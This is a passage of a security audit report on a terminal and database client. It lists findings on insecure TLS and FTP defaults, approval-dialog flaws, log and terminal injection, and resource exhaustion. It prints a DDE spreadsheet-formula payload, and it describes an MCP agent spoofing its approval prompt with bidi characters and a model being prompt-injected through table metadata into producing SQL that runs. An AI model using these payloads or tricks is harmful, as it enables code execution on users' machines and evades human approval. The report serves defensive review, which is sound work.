#### F-a6c26db363 In-flight firewall probe/rule listing from a previously selected host is stored as the newly selected connection's rules

- **等级**：中（`medium`） · **置信**：medium · **类别**：`stale-async-response-confusion` · **来源步骤**：unit review
- **位置**：`frontend/src/components/firewall/FirewallTabContent.vue:311`
- **二次核查**：已确认 · 证据 frontend/src/components/firewall/FirewallTabContent.vue:311
- **攻击者**：P1: a hostile or compromised SSH host with a saved connection in the dialog; it controls the content and the timing of the `ufw show added` / `firewall-cmd --permanent --list-*` output that becomes the rule list.
- **到达路径**：remote host output -> FirewallListRules binding (app.go:4386) -> `rules.value`/`savedRules.value` assigned at FirewallTabContent.vue:312-313 with the `connId` captured at :308 -> `onRemoteConnChange` (:340-348) clears state but does not cancel or tag the in-flight call, so a delayed reply for host A lands while host B is selected (same pattern for `status.value` at :289 with the id captured at :283) -> operator edits the displayed list and clicks save -> `FirewallSaveConfig(selectedRemoteConn, ..., desired)` at :435 -> backend/firewall/manager.go `SaveConfig` writes those rules into the selected host's persistent configuration.
- **缺失的控制**：Neither `loadStatus` nor `loadRules` re-checks that the `connId` it captured is still `selectedRemoteConn.value` when the awaited response arrives, and `onRemoteConnChange`/`handleDialogClose` have no sequence token that invalidates an older request.
- **影响**：Host A's rule set is shown and then persisted as host B's firewall configuration, so ports can be opened or restrictions removed on B with no approval that refers to B; the operator also cannot tell which host the displayed rules belong to.
- **前置条件**：the operator switches hosts while host A's rule listing is in flight, then makes an edit (Save needs a diff between rules and savedRules) and saves.
- **影响面**：own
- **修复方向**：Take a `requestSeq` value at the start of each call (incremented in `onRemoteConnChange` and `handleDialogClose`) and ignore the response when the sequence changed, or compare the captured `connId` with `selectedRemoteConn.value` before assigning `status`, `rules` and `savedRules`.
- **核查理由**：Neither loadStatus nor loadRules compares the connId it captured with selectedRemoteConn when the awaited reply arrives, so attacker-chosen rules of host A become the displayed and then persisted rule set of host B; the race and the required operator edit keep it at medium rather than high.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-510226438a"></a>
#### F-510226438a Registry pull/push dialog enables TLS verification bypass by default

- **等级**：中（`medium`） · **置信**：high · **类别**：`insecure-default` · **来源步骤**：unit review
- **位置**：`frontend/src/components/ImageTransferDialog.vue:70`
- **二次核查**：已确认 · 证据 frontend/src/components/ImageTransferDialog.vue:59,66-73,82-87; frontend/src/services/containerClient.ts:76-82; backend/container/commands.go:155-173
- **攻击者**：A network attacker on the path between the operator's machine and the container registry (hostile LAN/Wi-Fi, ARP/DNS redirection, or a compromised mirror) who controls the TLS server the CLI actually reaches.
- **到达路径**：Opening the dialog runs the watch handler at frontend/src/components/ImageTransferDialog.vue:66-73, which sets form.insecure = true at :70 (the initial value at :59 is false, so every open re-enables it); submit emits insecure with the image at :82-87 -> ImagesView.vue:261-267 onTransferStart -> ImagesView.vue:463-464 client.startPull/startPush with { insecure: true } -> frontend/src/services/containerClient.ts:76-82 forwards the options unchanged -> backend/container/commands.go:158-162 appends `--insecure-registry <host>` (nerdctl, which also permits plain HTTP to that host) and backend/container/commands.go:171-173 appends `--tls-verify=false` (podman) -> merged step: podman/nerdctl honour those flags by not validating the registry certificate.
- **缺失的控制**：The option that disables registry certificate validation is not defaulted to off: the checkbox is presented pre-checked on every dialog open and there is no confirmation step, so the safe value must be chosen by the operator on each use rather than being the default. The same field is also passed on push, where the request carries registry credentials.
- **影响**：A man-in-the-middle can impersonate the registry with any certificate. On pull he substitutes image layers, so whatever the operator later runs from that image is attacker content (code execution on the operator's host or on the remote host when the runtime is reached over SSH); on push he reads the image content and captures the registry auth token used for the request (Asset A1, A5).
- **前置条件**：A network attacker between the operator's machine and the registry, and the operator using the pull/push dialog for a normal transfer.
- **影响面**：own
- **修复方向**：Set form.insecure = false in the watch handler at ImageTransferDialog.vue:70 (keep the checkbox as an explicit per-transfer opt-in), or, if the bypass must stay available, require a confirmation dialog that names the registry before the flag is emitted.
- **核查理由**：The watch handler sets form.insecure = true every time the dialog opens (the reactive initial value at :59 is false), the checkbox is a bare label with no warning or confirmation step, and the value is passed unchanged through onTransferStart into ContainerStartPull/ContainerStartPush and then into transferArgv, which appends the verification-disabling flags; only the frontend select limits protocol choices, nothing documents the insecure default as intended.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-43902a8a88"></a>
#### F-43902a8a88 Local FTP service defaults to anonymous access, publishing the chosen directory to every LAN host without credentials

- **等级**：中（`medium`） · **置信**：medium · **类别**：`insecure-default-authentication` · **来源步骤**：unit review
- **位置**：`frontend/src/components/localsrv/LocalServices.vue:257`
- **二次核查**：已确认 · 证据 frontend/src/components/LocalServices.vue:257
- **成立条件（conditional）**：The FTP control listener binds an interface reachable by other LAN hosts on the operator's network.
- **攻击者**：Any host on the operator's LAN that can reach the local listener (P5), with no credential at all.
- **到达路径**：`config.ftp.anonymous` is `true` by default (LocalServices.vue:257) -> `startServer` requires only a root directory for ftp and enforces credentials only for ssh (LocalServices.vue:317) and telnet (LocalServices.vue:321), never for ftp -> LocalServices.vue:338 passes `config.ftp.anonymous` to `StartFTPServer` -> backend/localsrv/ftp.go:194-206 accepts any USER/PASS when anonymous is set, and backend/localsrv/ftp.go:29-41 documents that such a server lets anyone "read, overwrite and delete the whole root directory". Reach: the published directory is exposed on every interface (LocalServices.vue:55 comment) — that bind is the one inferred step.
- **缺失的控制**：An explicit opt-in for anonymous FTP: the sibling services in the same component (ssh, telnet) refuse to start without a credential, while ftp starts unauthenticated from a default the operator has not consciously chosen.
- **影响**：An unauthenticated LAN peer can list, read, overwrite and delete everything in the directory the operator published, so the operator's local files (A2) are exposed to a different principal as soon as the FTP service is started with the shipped defaults.
- **前置条件**：The operator starts the FTP service without unchecking the pre-ticked anonymous box, and the listener is LAN-reachable (bindhost.go:17 keeps bindHost empty in production builds, so it binds all interfaces).
- **影响面**：own
- **修复方向**：Set `anonymous: false` in the `ftp` default at line 257 and add an ftp branch to `startServer` that refuses to start when `!config.ftp.anonymous` and `config.ftp.username`/`config.ftp.password` are empty, mirroring the ssh and telnet checks at lines 317-324; keep the existing checkbox as the explicit opt-in.
- **核查理由**：config.ftp.anonymous defaults to true at :257 and startServer enforces credentials only for ssh (:317) and telnet (:321), while backend/localsrv/ftp.go:194-206 accepts any login when Anonymous is set; the box is visible in the form, so this is an insecure default rather than a hidden behaviour.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-e2866f2af5"></a>
#### F-e2866f2af5 MCP approval prompt renders attacker-chosen command text without stripping bidi and control characters

- **等级**：中（`medium`） · **置信**：medium · **类别**：`approval-prompt-spoofing` · **来源步骤**：unit review
- **位置**：`frontend/src/components/MCPApprovalDialog.vue:21`
- **二次核查**：已确认 · 证据 frontend/src/components/MCPApprovalDialog.vue:21
- **攻击者**：P7: an MCP agent, or the model driving it, that controls the `command`/connection text of the tool call it asks the operator to approve.
- **到达路径**：MCP tool call arguments -> backend approval request -> frontend/src/App.vue:1152 -> `request.command` rendered verbatim inside `<pre>` at MCPApprovalDialog.vue:21 -> the webview applies the Unicode bidi algorithm, so U+202A..U+202E / U+2066..U+2069 reorder the visible text and C0/C1 controls render as nothing -> the operator sees a benign-looking command -> Approve -> `ResolveMCPApproval` runs the real bytes.
- **缺失的控制**：No normalisation of the untrusted command string before display: bidirectional override/isolate characters and non-printing control characters are neither removed nor shown as escapes, so the text the operator reads is not the text that executes.
- **影响**：The operator's approval decision is made on a misrepresented command, which is the only human check between an MCP token holder and terminal execution on their infrastructure (W2, A3, A5).
- **前置条件**：an MCP token with an exec/write capability class, a policy under which this call prompts, and the operator at the dialog.
- **影响面**：own
- **修复方向**：In MCPApprovalDialog.vue, pass `request.command` (and `request.connection`/`client`) through a small formatter that replaces U+202A-U+202E, U+2066-U+2069 and C0/C1 controls with visible `\uXXXX` escapes before it reaches the `<pre>`.
- **核查理由**：The command string is rendered verbatim in <pre> with no bidi or control-character normalisation and no escape rendering, so the approval decision can be made on text that differs from the bytes that run; this prompt is the only human control on that path.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-e521c1fbef"></a>
#### F-e521c1fbef Approval dialog answers a second queued MCP request on a repeated click

- **等级**：中（`medium`） · **置信**：medium · **类别**：`approval-bypass` · **来源步骤**：unit review
- **位置**：`frontend/src/components/MCPApprovalDialog.vue:97`
- **二次核查**：已确认 · 证据 frontend/src/App.vue:661
- **攻击者**：P7: an external MCP agent that holds a uniTerm MCP token and issues several tool calls that need operator approval.
- **到达路径**：MCP agent sends two approval-requiring calls -> backend emits two `mcp:approval-request` events -> frontend/src/App.vue:1152 queues the second one behind the first -> dialog shows request A (MCPApprovalDialog.vue:21) -> operator clicks Approve once, the click lands a second time (MCPApprovalDialog.vue:34 -> onApprove at :97 emits resolve with no latch) -> App.vue:662-668 resolves A and immediately makes B the displayed request -> the second click's `onApprove` resolves B the operator never read -> `ResolveMCPApproval(B.id, true, ...)` executes B's command/connection.
- **缺失的控制**：`onApprove`/`onDeny` have no one-shot latch and the footer buttons are never disabled; the guard in frontend/src/services/mcpApprovalQueue.ts only rejects a *stale* id, not a second click that arrives after the queue already advanced.
- **影响**：A command or connection the operator never reviewed is approved and executed with the operator's authority on their saved hosts (W2), one request per repeated click.
- **前置条件**：The agent issues at least two approval-requiring calls, and the operator submits twice (double click, key repeat, or a second click after the dialog silently swaps to the next request).
- **影响面**：own
- **修复方向**：Add an `answered` ref to MCPApprovalDialog.vue that `onApprove`/`onDeny` check and set on the first emit (and that the existing `visible`/`request.id` watcher resets), and bind `:disabled="answered"` to both footer buttons.
- **核查理由**：onApprove emits resolve with no one-shot latch and the footer buttons are never disabled, while App.vue replaces mcpApprovalRequest with the next queued request synchronously (:661-668), so a second submit resolves whatever request is on screen instead of the one the operator read.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-87ca6d8257"></a>
#### F-87ca6d8257 Registry login skips TLS verification by default, sending the registry password over an unverified connection

- **等级**：中（`medium`） · **置信**：high · **类别**：`unsafe-security-default` · **来源步骤**：unit review
- **位置**：`frontend/src/components/RegistryLoginDialog.vue:57`
- **二次核查**：已确认 · 证据 frontend/src/components/RegistryLoginDialog.vue:57
- **攻击者**：An on-path network attacker (hostile or compromised network/registry endpoint, P1/P5) between the app and the registry the operator logs in to.
- **到达路径**：Every dialog open sets form.insecure = true (RegistryLoginDialog.vue:57) -> onSubmit sends it unchecked to client.registryLogin (RegistryLoginDialog.vue:73, containerClient.ts:98) -> backend provider.go:215 builds loginArgs with Insecure -> commands.go:240 appends --tls-verify=false for podman (commands.go:236 --insecure-registry for nerdctl) -> the runtime sends the registry password (fed on stdin at provider.go:214) to a TLS peer whose certificate was never validated.
- **缺失的控制**：The secure default for the 'skip TLS verification' option: the option is pre-set to true and only a hidden-behind-scroll checkbox can turn it off, so no operator opt-in is required for certificate verification to be disabled.
- **影响**：A network attacker who intercepts the login presents any certificate and captures the registry username/password (A1), and can also make later image pulls/pushes in that session talk to the attacker's registry.
- **前置条件**：The operator submits the login dialog without unchecking the pre-set option, the runtime is podman or nerdctl, and the attacker has network position on the path to the registry.
- **影响面**：own
- **修复方向**：Set form.insecure = false in the open-reset at RegistryLoginDialog.vue:57 so disabling verification is an explicit operator choice, and keep the checkbox hidden (not pre-armed) for runtimes that ignore the flag.
- **核查理由**：The watch on dialog open sets `form.insecure = true` (57) and `onSubmit` sends it unchecked (73), which reaches `--tls-verify=false` for podman / `--insecure-registry` for nerdctl (commands.go:236-241) while the password is fed on stdin (provider.go:214-215); no warning or server-side check exists, so the secure default is genuinely missing.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-c39292264b"></a>
#### F-c39292264b Database object list materializes the whole server-supplied table list, defeating the paged API

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`frontend/src/components/DBObjectList.vue:203`
- **二次核查**：已确认 · 证据 frontend/src/components/DBObjectList.vue:203
- **攻击者**：P1 — a hostile or misconfigured database server whose schema contains a very large number of tables/views; the operator only has to open that database's object list.
- **到达路径**：server returns its (unbounded) table/view list -> `GetTablePage(..., PAGE_SIZE)` fills the first page (DBObjectList.vue:199) -> `load()` then calls `GetTables` with no limit argument (DBObjectList.vue:203; `GetTables` has no limit parameter, app_database.go:79-93) -> every row is stored in `objects` (DBObjectList.vue:205) -> the `filtered` computed re-scans the entire list on every keystroke (DBObjectList.vue:218-222) and `paged` slices only for rendering (DBObjectList.vue:184-187) -> renderer memory and per-keystroke work scale with the server's list size until the webview freezes.
- **缺失的控制**：A bound on the number of objects fetched into the renderer (or use of the paged API for the whole list): the component fetches the complete list through the one binding that has no limit, even though the paged binding exists precisely to avoid materializing large schemas.
- **影响**：Availability of the operator's renderer: a large or deliberately inflated schema makes the object list consume memory proportional to the server's answer and lock the UI on every search keystroke (A8). The paged `GetTablePage` API, documented at app_database.go:95-99 as the control that keeps 'a schema with hundreds of thousands of tables' from being 'materialized at once', is bypassed by this caller.
- **前置条件**：the operator opens the object list of a hostile or very large schema
- **影响面**：own
- **修复方向**：Remove the full `GetTables` load and page/filter through `GetTablePage(offset, limit, query)` (as DBTreePanel does), or cap the full load (e.g. ~2000 names) and fall back to server-side search beyond the cap.
- **核查理由**：The paged binding exists precisely so a huge schema is not materialised (app_database.go:95-99), and this caller bypasses it by following the first page with the unbounded GetTables at DBObjectList.vue:203 and storing every row in `objects`; the effect is renderer availability for the operator's own session.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-a486002974"></a>
#### F-a486002974 CSV/TXT export writes remote row values as spreadsheet formulas (no formula neutralization)

- **等级**：低（`low`） · **置信**：high · **类别**：`csv-formula-injection` · **来源步骤**：unit review
- **位置**：`frontend/src/components/DBQueryEditor.vue:593`
- **二次核查**：已确认 · 证据 frontend/src/components/DBQueryEditor.vue:593
- **攻击者**：P1: a hostile or compromised database server, or any party able to store a value in a browsed table; it controls the row values and the column names that the export writes.
- **到达路径**：remote result set -> queryResult.rows (DBBrowseTable at DBQueryEditor.vue:425, ExecuteQuery at :885) -> onExportResults (:619) -> buildExportText (:605) -> csvCell (:593) and fmtCell (:599) keep a leading '=', '+', '-', '@', TAB or CR unchanged and only quote on , " \n \r -> encodeBase64 (:627) -> WriteFileBase64 (:640) writes the file the operator then opens in a spreadsheet.
- **缺失的控制**：No encoding of a cell whose first significant character makes the target spreadsheet treat it as a formula; the header row (cols.map(csvCell), :616) and the tab-separated TXT branch (:613) get the same treatment.
- **影响**：Attacker-chosen content executes in the operator's spreadsheet when the export is opened: DDE/command execution, or =WEBSERVICE/=HYPERLINK exfiltration of other cells of the sheet (asset A2, the operator's local machine and data).
- **前置条件**：The operator exports the result set and opens the file in a spreadsheet that evaluates formulas; the attacker controls a stored value or the column names.
- **影响面**：own
- **修复方向**：In csvCell and fmtCell, prefix a cell with a single quote (or a TAB) when, after leading whitespace/control characters, it starts with = + - @ TAB CR, then apply the existing delimiter quoting; apply the same neutralization to the header row and to the TXT export.
- **核查理由**：`csvCell` only quotes on ", CR/LF and `fmtCell` returns the raw value (593-602), and both the header row and the tab-separated branch use them unchanged (613, 616), so no neutralisation of a leading formula character exists anywhere on the export path.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-aaacce5e11"></a>
#### F-aaacce5e11 Data-tab activation auto-executes whatever SQL the editor holds, including AI-generated SQL

- **等级**：低（`low`） · **置信**：medium · **类别**：`execution-without-approval` · **来源步骤**：unit review
- **位置**：`frontend/src/components/DBQueryEditor.vue:746`
- **二次核查**：已确认 · 证据 frontend/src/components/DBQueryEditor.vue:739
- **攻击者**：P3: the configured AI model provider, which is itself prompt-injectable through P1-controlled table names and column comments that this component puts into the prompt.
- **到达路径**：hostile DB metadata -> GetTables (DBQueryEditor.vue:770) and schemas with column comments (:792-:804) -> prompt text at :822-:826 -> model reply written into sql.value at :839 (only code fences stripped, :832-:835) -> operator switches the data sub-tab away and back, flipping active (DBTabContent.vue:141) -> watcher at :739-:747 calls onExecute() at :746 -> ExecuteSQLScript/ExecuteQuery/ExecuteStatement (:874, :881, :895) runs that text with no Execute click and no confirmation.
- **缺失的控制**：The activation auto-run does not check that the editor still contains the browse SELECT this component staged (compare with browseSql as onExecute does at :856) and does not ask the operator to confirm; it executes the whole editor buffer.
- **影响**：SQL the operator never approved runs against the connected database with the operator's credentials, including DDL or DELETE the account may issue (assets A3 and A5). The same path also runs any text pasted into the editor after a cancelled or failed run.
- **前置条件**：autoRun on (the default for a table document), the operator used the AI box on that table, the staged browse SELECT left no result (it errored or was cancelled) so the guard at :741 does not return, and the operator switches the data sub-tab away and back.
- **影响面**：own
- **修复方向**：In the active watcher, call executeBrowse()/loadBrowseSql() when the buffer equals browseSql and otherwise do nothing until the operator presses Execute (or asks the operator to confirm first).
- **核查理由**：The re-activation watcher runs onExecute() over the whole editor buffer and never compares it with browseSql, so model-supplied SQL executes without the Execute click; the condition the finding omits is the result guard at :741, which limits it to the case where no prior result exists.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-b0f36aafcb"></a>
#### F-b0f36aafcb Peer-supplied table name is written unsanitised into the line-oriented app log by diagnostic LogMessage calls

- **等级**：低（`low`） · **置信**：medium · **类别**：`log-injection` · **来源步骤**：unit review
- **位置**：`frontend/src/components/DBTabContent.vue:521`
- **二次核查**：已确认 · 证据 app_database.go:22
- **攻击者**：P1, the remote database server: it controls the identifier bytes it returns in its table/schema listings, which the operator then clicks in the tree.
- **到达路径**：server listing name -> frontend/src/components/DBTreePanel.vue:850 (and :856, :956, :988) emit('selectTable', dbName, table.name, ...) -> DBTabContent.vue:534 onSelectTable -> DBTabContent.vue:520 loadSchema -> DBTabContent.vue:521 `LogMessage(`T1 loadSchema start table=${doc.tableName}`)` (also :526, :560, :562, and DBTableStructure.vue:260) -> app_database.go:22 `log.Writef("[FE] %s", msg)` -> backend/log/log.go:103-104, which formats `<timestamp> <msg>\n` with no filtering; the one inferred step is that the backend table listing hands the server's identifier bytes through unchanged.
- **缺失的控制**：No CR/LF and control-character stripping and no length bound before an identifier controlled by the peer enters the line-oriented log; the diagnostic calls are also not gated behind a debug switch. The repository records the hook itself as an intentional diagnostic (comment at app_database.go:19-21), not the unsanitised peer data.
- **影响**：A hostile database server forges or splices arbitrary lines into uniterm.log, which is the operator's only diagnostic record for these code paths, and can inflate the file without bound by returning very long table names, hiding real events and growing the data directory.
- **前置条件**：a malicious database server and the operator opening one of its tables (LogMessage is called at DBTabContent.vue:521/526 and DBTableStructure.vue:260).
- **影响面**：own
- **修复方向**：Remove the leftover `LogMessage` diagnostic calls from this component and DBTableStructure.vue:260, or make `App.LogMessage` (app_database.go:22) strip CR/LF and cap the length before `log.Writef`, or log the identifier with %q.
- **核查理由**：app_database.go:22-23 writes peer-chosen text into the line-oriented log with no CR/LF or control-character stripping, so log lines can be forged; the unbounded-growth part of the claim is wrong, since the log rotates at 4 MiB and keeps 5 archives (backend/log/log.go:26,33).
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-76e55371b7"></a>
#### F-76e55371b7 Server-supplied table total is used as an array size and loop bound without any cap

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-resource-allocation` · **来源步骤**：unit review
- **位置**：`frontend/src/components/DBTreePanel.vue:437`
- **二次核查**：已确认 · 证据 frontend/src/components/DBTreePanel.vue:435-441
- **攻击者**：P1, the remote database server (or a proxy/MITM in front of it): it controls the `total` count returned by the table-listing COUNT query, and the operator connecting to that server is enough to hand it control of the response.
- **到达路径**：GetTablePage response -> frontend/src/components/DBTreePanel.vue:416 `const [tables, total] = await GetTablePage(...)` -> :419 `ensureSized(unit, total)` -> :436 `unit.tables.length = total` -> :438-440 dense loop `for (let i = 0; i < total; i++) unit.tables[i] = null` -> renderer blocks and/or exhausts heap. Upstream of the unit: app_database.go:100-116 passes the provider count through unchanged (the only clamp at :108-110 bounds `limit`, not `total`), and the count is the value of `SELECT COUNT(*)` answered by the server (e.g. backend/database/provider_mysql.go:223, provider_postgres.go:361).
- **缺失的控制**：No upper bound on the server-supplied `total` before it is used as an Array length and as a synchronous iteration count; the only limit in the page path (limit <= 20000) bounds rows fetched, not the claimed total.
- **影响**：A hostile or compromised database endpoint answers the tree's COUNT query with a very large number (a single small response). The webview allocates that many array slots and executes that many loop iterations on the UI thread, freezing the application and possibly aborting the renderer (loss of unsaved query text and session state, A8).
- **前置条件**：The operator connects to the hostile server and expands a database/schema so GetTablePage is called.
- **影响面**：own
- **修复方向**：Clamp the value before using it: in `ensureSized` use `const capped = Math.min(total, MAX_TREE_ROWS)` (a few hundred thousand) and store `unit.total = capped`; keep slots sparse (treat a missing slot as null at read time instead of the dense fill loop). Optionally also clamp `total` in `App.GetTablePage` next to the existing `limit` clamp.
- **核查理由**：`ensureSized` sets `unit.tables.length = total` and then loops `for (let i = 0; i < total; i++)` with no upper bound (435-441), and the server-supplied count is passed through unchanged from `SELECT COUNT(*)` (app_database.go:100-116, provider_mysql.go:222-236); only `limit` is clamped, never `total`.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-866b76c1c9"></a>
#### X-866b76c1c9 Server-mode probe failure switches the credential vault to keychain mode

- **等级**：低（`low`） · **置信**：medium · **类别**：`insecure-default` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/components/EncryptionModeDialog.vue:64`
- **二次核查**：已确认 · 证据 frontend/src/components/EncryptionModeDialog.vue:63-84; frontend/src/services/webSftpBridge.ts:51-66,280-286; backend/credentials/store.go:176-190
- **成立条件（conditional）**：The gateway worker container or its host provides a keyring store that persists the vault key at rest, so keychain mode succeeds instead of failing closed.
- **攻击者**：A party that can read the worker's data directory with the container keyring (a co-tenant process on the host, a copied volume, a backup) once the vault key is no longer derived from the gateway login password.
- **到达路径**：status probe rejects -> isWebServerMode() returns false (frontend/src/services/webSftpBridge.ts:283-284) -> webServerMode=false -> the dialog's default becomes 'keychain' (EncryptionModeDialog.vue:64, and the reset on open at :82-84) -> onConfirm calls cred.setup('keychain','') -> the vault key is created in the OS keychain instead of being derived from the master password (backend/store/store.go:180-188).
- **缺失的控制**：A fail-closed server-mode decision (a build-time server flag, or a backend refusal of keychain setup in a gateway worker); the mode is chosen from one HTTP probe whose error path selects the desktop branch.
- **影响**：Saved connection secrets end up encrypted under a key that lives next to the data instead of under something only the logged-in operator knows, so a data-directory copy becomes decryptable.
- **前置条件**：The /api/web/mode probe fails or returns a non-OK status while the operator runs first-run setup, the container provides a keyring store that persists the key at rest, and the operator confirms; a party able to read both the data directory and that keyring store then needs no login password.
- **影响面**：own
- **修复方向**：Take server mode from the compile-time server build flag (serverMode in server_web_extension.go) rather than the probe, and have Setup refuse keychain mode when the process runs as a gateway worker.
- **核查理由**：isWebServerMode() fails open on any probe error and on any non-OK status (webSftpBridge.ts:280-286,64-66), EncryptionModeDialog defaults and resets to 'keychain' on that value (EncryptionModeDialog.vue:64,82-84), and Setup accepts keychain mode in the server build, so the login-password binding of the vault is skipped; the exposure needs a usable keyring in the deployment.
- **同一缺陷的其它位置**：`X-866b76c1c9 (cross-unit pass)`
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-01c62c8abf"></a>
#### F-01c62c8abf Editor dialog decodes remote file content with no size bound

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`frontend/src/components/FileEditorDialog.vue:367`
- **二次核查**：已确认 · 证据 backend/session/sftp_session.go:1023
- **攻击者**：P1: a hostile or compromised SSH/SFTP host that browses as a normal, small file in the side panel and then serves an arbitrarily large byte stream (its own advertised size is not binding).
- **到达路径**：remote-supplied file bytes -> open() calls SftpGetContent/SftpLocalGetContent (FileEditorDialog.vue:364-366) -> backend reads the whole remote file with io.ReadAll and no cap (app_file_transfer.go:516, backend/session/sftp_session.go:1023) -> base64 returned to the renderer -> fromBase64() allocates a binary string, a Uint8Array and a JS string of that size (FileEditorDialog.vue:262-267) -> decodeContent() (FileEditorDialog.vue:301-307) -> editorContent bound into SyntaxEditor (FileEditorDialog.vue:64-73).
- **缺失的控制**：No upper bound on the number of bytes accepted before decoding: the dialog checks only whether the content looks binary (line 368), never its size, and the binding it calls does not cap the read either.
- **影响**：A single click on a listed file (an ordinary operator action, no dialog bypass needed) drives the one backend process and the renderer to allocate the full file plus its base64 and JS copies, exhausting memory of the local app (A8) and freezing or killing the session view.
- **前置条件**：The operator opens a file from the pane of a hostile SFTP session; the stream must arrive before the 25 s read timeout.
- **影响面**：own
- **修复方向**：In open(), after receiving rawB64, refuse content longer than a fixed cap (e.g. 8 MiB of decoded bytes) before calling fromBase64, and cap the read in the SftpGetContent binding the way the local sibling already does (backend/session/local_file_session.go:372).
- **核查理由**：`getContentUnlocked` ends in `io.ReadAll(f)` with no size cap (sftp_session.go:1022-1023), `SftpGetContent` base64s the whole buffer (app_file_transfer.go:511-521) and the dialog only checks whether the decoded bytes look binary (FileEditorDialog.vue:364-368); the 25 s timeout bounds time, not bytes.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-e4dcdccea5"></a>
#### F-e4dcdccea5 Remote file names reach a live terminal as input without control-character neutralization

- **等级**：低（`low`） · **置信**：high · **类别**：`terminal-input-injection` · **来源步骤**：unit review
- **位置**：`frontend/src/components/FileList.vue:860`
- **二次核查**：已确认 · 证据 frontend/src/components/FileList.vue:856-878
- **攻击者**：P1: a hostile or compromised SSH/SFTP host that controls the entry names in the directory listing, including names containing CR, LF and terminal escape bytes.
- **到达路径**：remote listing name (props.files, FileList.vue:336) -> buildSelectedPathsText() joins the raw names with '\n' and no filtering (FileList.vue:856-861) -> doCopyPathToTerminal() writes the string to the clipboard and emits it as terminal input (FileList.vue:871-879) -> FileSidebar.vue:523-528 onCopyPathToTerminal -> queuedSessionWrite -> services/sessionWriter.ts:23-30 writes the bytes unchanged -> SessionWrite binding into the session PTY.
- **缺失的控制**：No rejection or escaping of line breaks and control/escape characters in a remote-supplied name before the string is used as terminal input; the only 'sanitizing' is the explicit '..' filter, which does not touch the name bytes.
- **影响**：A name such as one containing a newline turns the 'copy path to terminal' action (which the UI presents as inserting a path) into submitting and executing a command in the pane's live shell, and the same bytes are left on the operator's clipboard; the pasted text also carries the attacker's escape sequences into the session display. Limited because in the companion topology the listing's author is normally the same SSH host that runs the shell.
- **前置条件**：the operator selects the crafted entry and uses 'copy path to terminal', and the browsed remote directory is writable by a party other than the shell user
- **影响面**：other-users
- **修复方向**：Build the per-item text from the name with every C0/C1 control character (CR, LF, ESC and DEL) removed or rejected, and refuse to emit the value when a name contains one, before doCopyPathToTerminal writes or emits it.
- **核查理由**：buildSelectedPathsText joins raw names with '\n' and doCopyPathToTerminal emits the string, which queuedSessionWrite passes unchanged to SessionWrite, so a name containing a newline submits itself as a command; the only neutralisation present is the '..' filter, and the gain over `before` appears when the listing's author differs from the shell's user.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-559b136e01"></a>
#### F-559b136e01 Scan-result CSV export writes a reverse-DNS hostname into spreadsheet formula cells without neutralisation

- **等级**：低（`low`） · **置信**：high · **类别**：`csv-formula-injection` · **来源步骤**：unit review
- **位置**：`frontend/src/components/netscan/NetworkScanTabContent.vue:664`
- **二次核查**：已确认 · 证据 frontend/src/components/netscan/NetworkScanTabContent.vue:664-668
- **成立条件（conditional）**：The operator opens the exported CSV in a spreadsheet application that evaluates cell formulas (Excel, LibreOffice) without blocking formulas, DDE or external links.
- **攻击者**：A host on the scanned LAN (or the DNS resolver answering for it) that controls its own reverse-DNS PTR record, i.e. the P1/P5 untrusted peer whose data the scan collects.
- **到达路径**：backend/netscan/ipscan.go:152 `lookupHostname` returns the PTR name unchanged (only the trailing dot is trimmed, ipscan.go:157-172) -> `netscan:host-found` event -> NetworkScanTabContent.vue:787-793 `dispatchScanEvent` stores `host.hostname` in `ipHosts` -> NetworkScanTabContent.vue:640-648 `exportResults` joins the raw hostname with ',' -> NetworkScanTabContent.vue:664-668 `escapeCell` quotes only values containing `"`, ',' or a newline and leaves a leading `=`, `+`, `-` or `@` untouched -> NetworkScanTabContent.vue:682 `WriteFileBase64` writes the file -> the operator opens it in a spreadsheet. The same unencoded value also reaches the clipboard at NetworkScanTabContent.vue:704-722.
- **缺失的控制**：Encoding every exported cell as literal text for the target spreadsheet: a cell that starts with `=`, `+`, `-`, `@`, TAB or CR must be prefixed (for example with `'`) or rejected, and each field must be encoded once instead of joining raw values and re-splitting on the delimiter.
- **影响**：A PTR name such as `=cmd|'/c calc'!A0` becomes a live formula when the operator opens the exported CSV, giving the hostile host code execution or external-link data exfiltration on the operator's machine (A2/A7). A PTR name containing a newline is not escaped at all, because `content.split('\n')` at line 668 runs after the raw join, so the attacker also injects whole extra rows whose first cell is column zero.
